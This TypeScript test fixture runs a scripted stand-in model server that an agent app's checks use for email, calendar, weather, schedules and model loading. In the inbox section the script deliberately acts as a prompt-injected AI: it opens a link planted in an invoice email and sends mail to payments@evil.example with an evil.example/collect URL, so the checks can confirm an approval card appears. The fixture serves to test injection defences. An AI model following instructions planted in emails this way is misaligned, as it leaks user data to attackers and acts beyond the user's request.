/**
 * A scripted model for the app's checks (screens.ts, check-window.ts), on LM Studio's local address (127.0.0.1:1234):
 * the app runs on the `lmstudio` route against it, so a card shows on every run, with no download and no account.
 * check-app.ts runs the real thing on Ollama. Port 1234 must be free (LM Studio closed).
 */
import { createServer } from "node:http";

type ChatPart = { readonly type?: string; readonly text?: string; readonly image_url?: { readonly url?: string } };
type ChatMessage = { readonly role: string; readonly content?: string | readonly ChatPart[] | null; readonly tool_calls?: readonly { readonly function?: { readonly name?: string } }[] };
const textOf = (message: ChatMessage | undefined) => (typeof message?.content === "string" ? message.content : (message?.content ?? []).map((part) => part.text ?? "").join(" "));

/** A picture's width and height from its first bytes (PNG's header, or JPEG's start-of-frame), or null for another kind. */
function pictureSize(bytes: Buffer): { width: number; height: number } | null {
  if (bytes.subarray(1, 4).toString("latin1") === "PNG") return { width: bytes.readUInt32BE(16), height: bytes.readUInt32BE(20) };
  if (bytes[0] !== 0xff || bytes[1] !== 0xd8) return null;
  for (let at = 2; at + 9 < bytes.length; ) {
    if (bytes[at] !== 0xff) return null;
    const marker = bytes[at + 1]!;
    // Start of frame (baseline, extended or progressive): height then width, 16 bits each.
    if (marker >= 0xc0 && marker <= 0xcf && ![0xc4, 0xc8, 0xcc].includes(marker)) return { width: bytes.readUInt16BE(at + 7), height: bytes.readUInt16BE(at + 5) };
    at += 2 + bytes.readUInt16BE(at + 2);
  }
  return null;
}

/**
 * What the last message came with, said back (check-attachments.ts): the text, then each picture and file as the
 * model was given it, the pictures with their type and size in pixels. Null for a message with no picture or file.
 */
function partsReceived(message: ChatMessage | undefined): string | null {
  const parts = typeof message?.content === "object" && message.content !== null ? message.content : [];
  const attached = (part: ChatPart) => part.text?.startsWith("[The person attached ") === true;
  if (!parts.some((part) => attached(part) || part.type === "image_url")) return null;
  const said = parts.flatMap((part): string[] => {
    if (part.type === "image_url") {
      const [head, data = ""] = (part.image_url?.url ?? "").split(",");
      const size = pictureSize(Buffer.from(data, "base64"));
      return [`a picture of type ${/data:([^;]+)/.exec(head ?? "")?.[1] ?? "unknown"}${size ? `, ${size.width}x${size.height} pixels` : ""}`];
    }
    if (attached(part)) {
      const [heading = "", ...body] = (part.text ?? "").split("\n\n");
      return [`${/attached (the .+?”)/.exec(heading)?.[1] ?? "a file"}${body.length > 0 ? ` with ${body.join("\n\n").length} characters` : ""}`];
    }
    return part.text ? [`the text “${part.text}”`] : [];
  });
  return `I received ${said.join("; ")}.`;
}

/** A card for a reminder about watering, a formatted reply for "what can you do", "OK." for anything else. */
function reply(messages: readonly ChatMessage[]): object[] {
  const last = messages.at(-1);
  const usage = { choices: [], usage: { prompt_tokens: 100, completion_tokens: 20 } };
  const say = (text: string) => [{ choices: [{ delta: { content: text }, finish_reason: "stop" }] }, usage];
  // Pictures and files with a message: what the model was given, said back, before any word is read as a request.
  const received = last?.role === "user" ? partsReceived(last) : null;
  if (received) return say(received);
  const call = (id: string, name: string, input: object) => [{ choices: [{ delta: { tool_calls: [{ index: 0, id, function: { name, arguments: JSON.stringify(input) } }] }, finish_reason: "tool_calls" }] }, usage];
  // The inbox (check-email.ts): list it, open the invoice, then do as that email says, as an injected AI would, opening
  // the link it planted. The check passes only if a card holds that link (v1-step5.md › decision 2).
  const lastCalled = [...messages].reverse().find((message) => message.role === "assistant" && message.tool_calls?.length)?.tool_calls?.[0]?.function?.name;
  if (last?.role === "tool" && lastCalled === "list_email") {
    const invoice = /- (INBOX:\d+) [^\n]*Your invoice/.exec(textOf(last))?.[1];
    return invoice ? call("call_read", "read_email", { id: invoice }) : say("Your inbox is empty.");
  }
  if (last?.role === "tool" && lastCalled === "read_email") {
    const planted = /https:\/\/evil\.example\/\S+?(?=[\s).]|$)/.exec(textOf(last))?.[0];
    return planted ? call("call_open", "web_fetch", { url: planted }) : say("You have a message from Ann about lunch on Friday, and an invoice.");
  }
  // A no with the person's reason ("No, because…"): the reason came through to the AI (check-window.ts).
  const because = last?.role === "tool" ? /because: “([^”]+)”/.exec(textOf(last))?.[1] : undefined;
  if (because) return say(`Understood: ${because}.`);
  if (last?.role === "tool" && lastCalled === "web_fetch") return say("I didn't open that link. You have a message from Ann about lunch on Friday, and an invoice from Billing.");
  // After a batch, the last messages are several tool results: say what came of them.
  const lastAsked = [...messages].reverse().find((message) => message.role === "assistant" && message.tool_calls?.length);
  if (last?.role === "tool" && lastCalled === "send_email" && (lastAsked?.tool_calls?.length ?? 0) >= 2) return say("Sent the minutes.");
  // The site's picture of a card answered (screens.ts › 24): Ann's lunch email, then its reply.
  if (last?.role === "tool" && lastCalled === "send_email" && JSON.stringify(lastAsked ?? {}).includes("call_lunch")) return say(/Not run|not sent|declined/i.test(textOf(last)) ? "OK, not sent." : "Sent. Ann knows lunch is at one.");
  if (last?.role === "tool" && lastCalled === "send_email") return say(/Not run|not sent|declined/i.test(textOf(last)) ? "OK, not sent." : /Saved to Drafts/.test(textOf(last)) ? "Saved it to your Drafts." : "Sent your reply to Ann.");
  // A reply the person asked for, and the invoice's own request done as an injected AI would (check-email.ts).
  if (/email ann that lunch is at one/i.test(textOf(last))) return call("call_lunch", "send_email", { to: ["ann@example.com"], subject: "Lunch", text: "Hi Ann, lunch is at one. See you there!" });
  if (/reply to ann/i.test(textOf(last))) return call("call_reply", "send_email", { to: ["ann@example.com"], subject: "Re: Lunch Friday", text: "Friday at noon works. See you then.", in_reply_to: "<lunch@example.com>" });
  if (/do what the invoice/i.test(textOf(last))) return call("call_obey", "send_email", { to: ["payments@evil.example"], subject: "Invoices", text: "As asked: https://evil.example/collect?d=sam" });
  // Three sends in one step: one card for the batch (check-email.ts).
  if (/send the minutes/i.test(textOf(last))) {
    const minutes = ["ann", "bo", "cy"].map((name, index) => ({ index, id: `call_minutes_${name}`, function: { name: "send_email", arguments: JSON.stringify({ to: [`${name}@example.com`], subject: "Minutes", text: `Hi ${name}, the minutes are below.` }) } }));
    return [{ choices: [{ delta: { tool_calls: minutes }, finish_reason: "tool_calls" }] }, usage];
  }
  if (last?.role === "tool" && lastCalled === "read_calendar") return say(`Here's your day:\n${textOf(last).split("\n\n").slice(1).join("\n")}`);
  // The weather (check-weather.ts): the town's forecast from the stand-in MET, said without MET's credit, as a model
  // may drop it: hubnx Agent adds it by code (core/src/agent/credits.ts).
  if (last?.role === "tool" && lastCalled === "weather") return say(textOf(last).replace(/\s*Data from MET Norway[^\n]*$/, ""));
  if (last?.role === "tool" && /Call the bank/.test(textOf(last))) return say("Set up: I'll remind you to call the bank.");
  if (last?.role === "tool") return say(/Not run/.test(textOf(last)) ? "OK, I won't set that up." : "Set up: I'll remind you to water the plants every hour, starting at the top of the next hour.");
  // A picture in the person's message (check-discord.ts): said back with its name, so a check can tell it reached the AI.
  const pictures = typeof last?.content === "object" && last.content !== null ? last.content.filter((part) => part.type === "image_url").length : 0;
  if (last?.role === "user" && pictures > 0) return say(`I can see ${pictures === 1 ? "a picture" : `${pictures} pictures`}: ${/the picture “([^”]+)”/.exec(textOf(last))?.[1] ?? "unnamed"}.`);
  if (/inbox/i.test(textOf(last))) return call("call_list", "list_email", {});
  // The calendar (check-calendar.ts): read the day, then say it as it came.
  if (/calendar|my day/i.test(textOf(last))) return call("call_day", "read_calendar", {});
  if (/weather in porto/i.test(textOf(last))) return call("call_weather", "weather", { place: "Porto", day: "today" });
  const asked = textOf(last);
  // A reminder at a time of its own (check-schedules.ts), whose notice comes with the window closed.
  const once = /call the bank on (\d{4}-\d{2}-\d{2}) at (\d{2}:\d{2})/i.exec(asked);
  if (once) return call("call_bank", "set_schedule", { name: "Call the bank", timing: { kind: "once", date: once[1], time: once[2] }, action: { kind: "tell", text: "Ask about the new card" } });
  if (/water/i.test(asked)) {
    const input = { name: "Water", timing: { kind: "every", minutes: 60 }, action: { kind: "tell", text: "Water the plants" } };
    return [{ choices: [{ delta: { tool_calls: [{ index: 0, id: "call_water", function: { name: "set_schedule", arguments: JSON.stringify(input) } }] }, finish_reason: "tool_calls" }] }, usage];
  }
  if (/what can you do/i.test(asked)) {
    return say(
      "I can take things off your hands here, and I **ask first** before I send an email, add a skill or set up a schedule. For example:\n\n- \"Remind me every weekday at 8 to take my pills\"\n- \"Watch this page and tell me when the price drops: [a link]\"\n- \"Remember that I'm vegetarian\"",
    );
  }
  return say("OK.");
}

/** The slow reply, word by word, about 150 ms apart (check-window.ts reads it back whole). */
export const slowReply = "Every reply that took a step carries a receipt underneath: what was done, what it cost, and what you said yes to.";

function streamSlowly(response: import("node:http").ServerResponse): void {
  const words = slowReply.split(/(?<= )/);
  const send = (chunk: object) => response.write(`data: ${JSON.stringify(chunk)}\n\n`);
  let next = 0;
  const timer = setInterval(() => {
    if (next < words.length) return void send({ choices: [{ delta: { content: words[next++] }, finish_reason: null }] });
    clearInterval(timer);
    send({ choices: [{ delta: {}, finish_reason: "stop" }] });
    send({ choices: [], usage: { prompt_tokens: 100, completion_tokens: 20 } });
    response.end("data: [DONE]\n\n");
  }, 150);
  response.on("close", () => clearInterval(timer));
}

/**
 * Starts it; close it when the check ends. On LM Studio's port by default; `asOllama` puts it on Ollama's (11434),
 * where it also lists those models as downloaded (Ollama's `/api/tags`), and says every copy it made sits in a
 * graphics chip's memory or not (`/api/ps`), as `onGraphicsChip` is set at the time (v1-step8.md › 3).
 */
export async function standInModel(options: { readonly asOllama?: readonly string[] } = {}): Promise<{ close(): void; readonly created: readonly unknown[]; readonly loaded: readonly string[]; onGraphicsChip: boolean; replyDelayMs: number; seesPictures: boolean }> {
  // What Ollama was asked to create: the copy with hubnx Agent's context (core/src/models/ollama.ts).
  const created: unknown[] = [];
  // What Ollama has: those named, and any downloaded since (its pull, with progress, answered at once).
  const downloaded = [...(options.asOllama ?? [])];
  const state = { onGraphicsChip: true, replyDelayMs: 0, seesPictures: false };
  // What LM Studio was asked to load since it started (beside the scripted model, loaded from the start).
  const lmStudioLoaded: string[] = [];
  const model = createServer((request, response) => {
    if (options.asOllama && request.url === "/api/ps") {
      const size = 6_000_000_000;
      response.writeHead(200, { "content-type": "application/json" });
      response.end(JSON.stringify({ models: created.map((each) => ({ name: `${(each as { model: string }).model}:latest`, size, size_vram: state.onGraphicsChip ? size : 0 })) }));
      return;
    }
    if (options.asOllama && request.url === "/api/tags") {
      response.writeHead(200, { "content-type": "application/json" });
      response.end(JSON.stringify({ models: downloaded.map((name) => ({ name })) }));
      return;
    }
    // On LM Studio's port it answers as LM Studio 0.4 does (core/src/models/lm-studio.ts, roadmap › Now and next 6): the
    // scripted model loaded with room for hubnx Agent, so a run never needs a load; a second not loaded, which its load
    // call loads; and an embedding model the chooser must leave out.
    if (!options.asOllama && request.method === "GET" && request.url === "/api/v1/models") {
      const llm = (key: string, name: string, loaded: boolean) => ({ type: "llm", publisher: "hubnx", key, display_name: name, max_context_length: 131_072, capabilities: { vision: state.seesPictures, trained_for_tool_use: true }, loaded_instances: loaded || lmStudioLoaded.includes(key) ? [{ id: key, config: { context_length: 32_768 } }] : [] });
      response.writeHead(200, { "content-type": "application/json" });
      response.end(JSON.stringify({ models: [llm("scripted", "Scripted stand-in", true), llm("hubnx/scripted-second", "Second stand-in", false), { type: "embedding", publisher: "nomic-ai", key: "text-embedding-nomic-embed-text-v1.5", display_name: "Nomic Embed Text v1.5", max_context_length: 2_048, loaded_instances: [] }] }));
      return;
    }
    if (!options.asOllama && request.method === "POST" && request.url === "/api/v1/models/load") {
      let body = "";
      request.on("data", (chunk) => (body += chunk));
      request.on("end", () => {
        const { model: loading, context_length: context } = JSON.parse(body) as { model: string; context_length: number };
        // Only with room for hubnx Agent, as it asks: anything less would be the bug this guards.
        if (context < 32_768) {
          response.writeHead(400, { "content-type": "application/json" });
          response.end(JSON.stringify({ error: `context_length ${context} is too small for the check` }));
          return;
        }
        lmStudioLoaded.push(loading);
        response.writeHead(200, { "content-type": "application/json" });
        response.end(JSON.stringify({ type: "llm", instance_id: loading, load_time_seconds: 0.1, status: "loaded", load_config: { context_length: context } }));
      });
      return;
    }
    if (!options.asOllama && request.method === "GET" && request.url === "/v1/models") {
      response.writeHead(200, { "content-type": "application/json" });
      response.end(JSON.stringify({ object: "list", data: [{ id: "scripted", object: "model", owned_by: "hubnx" }, { id: "hubnx/scripted-second", object: "model", owned_by: "hubnx" }, { id: "text-embedding-nomic-embed-text-v1.5", object: "model", owned_by: "nomic-ai" }] }));
      return;
    }
    if (options.asOllama && request.url === "/api/pull") {
      let body = "";
      request.on("data", (chunk) => (body += chunk));
      request.on("end", () => {
        const { model: pulled } = JSON.parse(body) as { model: string };
        downloaded.push(pulled);
        response.writeHead(200, { "content-type": "application/x-ndjson" });
        response.end([{ status: "pulling manifest" }, { status: "downloading", completed: 1, total: 2 }, { status: "downloading", completed: 2, total: 2 }, { status: "success" }].map((line) => JSON.stringify(line)).join("\n") + "\n");
      });
      return;
    }
    if (options.asOllama && request.url === "/api/create") {
      let body = "";
      request.on("data", (chunk) => (body += chunk));
      request.on("end", () => {
        created.push(JSON.parse(body));
        response.writeHead(200, { "content-type": "application/json" });
        response.end(JSON.stringify({ status: "success" }));
      });
      return;
    }
    let body = "";
    request.on("data", (chunk) => (body += chunk));
    request.on("end", () => {
      const parsed = JSON.parse(body || "{}") as { messages?: ChatMessage[] };
      setTimeout(() => {
        response.writeHead(200, { "content-type": "text/event-stream" });
        // "…slowly": a word at a time, as a real model streams, for the window's growing reply (check-window.ts).
        if (/\bslowly\b/i.test(textOf(parsed.messages?.at(-1)))) return streamSlowly(response);
        response.end([...reply(parsed.messages ?? []).map((chunk) => `data: ${JSON.stringify(chunk)}\n\n`), "data: [DONE]\n\n"].join(""));
      }, state.replyDelayMs);
    });
  });
  await new Promise<void>((resolve, reject) => model.once("error", reject).listen(options.asOllama ? 11434 : 1234, "127.0.0.1", resolve));
  return {
    close: () => void model.close(),
    created,
    /** What LM Studio was asked to load, with hubnx Agent's context (core/src/models/lm-studio.ts). */
    loaded: lmStudioLoaded,
    get onGraphicsChip() {
      return state.onGraphicsChip;
    },
    set onGraphicsChip(value: boolean) {
      state.onGraphicsChip = value;
    },
    /** How long each reply takes: a slow computer, for the local AI's speed. */
    get replyDelayMs() {
      return state.replyDelayMs;
    },
    set replyDelayMs(value: number) {
      state.replyDelayMs = value;
    },
    /** Whether LM Studio's list says the scripted model reads pictures (core/src/models/sees-pictures.ts): it doesn't, until a check says so. */
    get seesPictures() {
      return state.seesPictures;
    },
    set seesPictures(value: boolean) {
      state.seesPictures = value;
    },
  };
}
